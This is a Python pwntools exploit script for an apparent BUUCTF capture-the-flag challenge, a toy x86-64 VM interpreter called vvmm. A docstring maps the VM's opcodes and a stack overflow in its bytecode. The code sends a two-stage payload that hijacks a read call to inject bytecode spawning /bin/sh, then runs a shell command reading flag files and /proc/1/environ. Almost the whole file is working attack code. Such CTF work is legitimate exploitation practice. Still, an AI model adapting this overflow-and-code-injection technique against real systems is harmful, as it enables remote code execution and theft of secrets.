#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
mvmp exploit (BUUCTF VM-protection challenge).

Target: vvmm is a tiny x86-64 VM interpreter (PIE, NX, no canary) that loads
./vmcode (474 bytes) into an mmap'd RWX region and interprets it.

VM summary (struct s = _DWORD[12], malloc'd; mmap base -> s[0..1]):
  s[2]=IP  s[3..8]=r0..r5  s[9]=SP  s[10]=flag(0/1/2)
  opcode byte = (case<<2)|type ; type = low 2 bits:
    type0: 3-byte big-endian imm24   type1: 1 byte reg
    type2: 2 bytes reg,reg           type3: 1 byte reg + 4-byte LE imm32
  key opcodes:
    type0 0x90 sub sp,4*imm   0x94 add sp,4*imm   0xc0 call rel
          0xd0 syscall(sysno, code+r0, r1, r2, r3, r4, r5)  # case 52
          0xd4 syscall(sysno, r0, code+r1, r2, r3, r4, r5)  # case 53
          0xcc syscall(sysno, r0, r1, r2, r3, r4, r5)       # case 51 (direct)
          0xec ret imm
    type3 0x0f mov reg,imm
  syscall numbers: read=0 write=1 execve=59 exit=60

vmcode logic:
  write(1,"What's your name?\n") -> read(0, 0x2FFC4, 80) into a *24-byte* VM
  stack buffer (overflow!) -> write(1,"hello " + name) -> exit(0).

Exploit (no host leak / no libc needed):
  Stage 1: send 60 bytes overflowing the VM stack (mmap is 0x30000 bytes; the
  buffer sits at 0x2FFC4 so only 60 bytes fit before 0x30000). Overwrite:
    [0x2FFDC] get_name return addr  -> 0xbb  (the vmcode "read" wrapper)
    [0x2FFE0] read-wrapper ret addr -> 0x200 (injected code addr)
    [0x2FFE4] fd=0  [0x2FFE8] dest=0x200  [0x2FFEC] count=len(vm)
  Stage 2: the redirected read re-reads our injected vmcode into code+0x200,
  then jumps to it. The injected code does execve("/bin/sh", NULL, NULL) using
  syscall opcode 0xd0 (case 52) which turns reg0 into the host pointer
  code_base+r0; reg1/reg2 are passed directly so argv/envp are NULL.
"""

from pwn import *
import sys

context(arch='amd64', os='linux')

HOST = "127.0.0.1"   # <-- remote host
PORT = 9997          # <-- remote port (CTF2/wetolink: SSL)

DEST   = 0x200   # where injected vmcode lands (free RWX space)
BINSH  = 0x216   # offset of "/bin/sh" inside injected payload


def exploit(io):
    # ---- injected vmcode: execve("/bin/sh", NULL, NULL) ----
    vm  = b'\x0f\x00' + p32(BINSH)   # mov r0, &"/bin/sh"
    vm += b'\x0f\x01' + p32(0)       # mov r1, 0   (argv=NULL, direct)
    vm += b'\x0f\x02' + p32(0)       # mov r2, 0   (envp=NULL, direct)
    vm += b'\xd0\x00\x00\x3b'        # syscall 59  (case 52 -> execve(code+r0,r1,r2))
    vm += b'/bin/sh\x00'
    assert len(vm) < 0x100

    # ---- stage 1: overflow the 24-byte VM-stack buffer ----
    payload1  = b'A' * 24
    payload1 += p32(0xbb)             # [0x2FFDC] get_name ret -> read wrapper
    payload1 += p32(DEST)             # [0x2FFE0] read-wrapper ret -> injected code
    payload1 += p32(0)                # [0x2FFE4] fd
    payload1 += p32(DEST)             # [0x2FFE8] read dest
    payload1 += p32(len(vm))          # [0x2FFEC] read count
    payload1 += b'B' * (60 - len(payload1))   # pad to exactly 60 bytes
    assert len(payload1) == 60

    io.recvuntil(b"What's your name?\n")
    io.send(payload1)
    io.recvuntil(b"hello ")           # first read done
    io.send(vm)                       # stage 2: inject execve vmcode

    # got shell
    io.sendline(b'cat /flag /flag.txt flag 2>/dev/null; cat /proc/1/environ 2>/dev/null | tr "\\0" "\\n" | grep -i flag; id')


def main():
    if len(sys.argv) > 1 and sys.argv[1] == 'local':
        io = process(['./vvmm'])
    else:
        io = remote(HOST, PORT, ssl=True, sni=HOST)
    exploit(io)
    io.interactive()


if __name__ == '__main__':
    main()
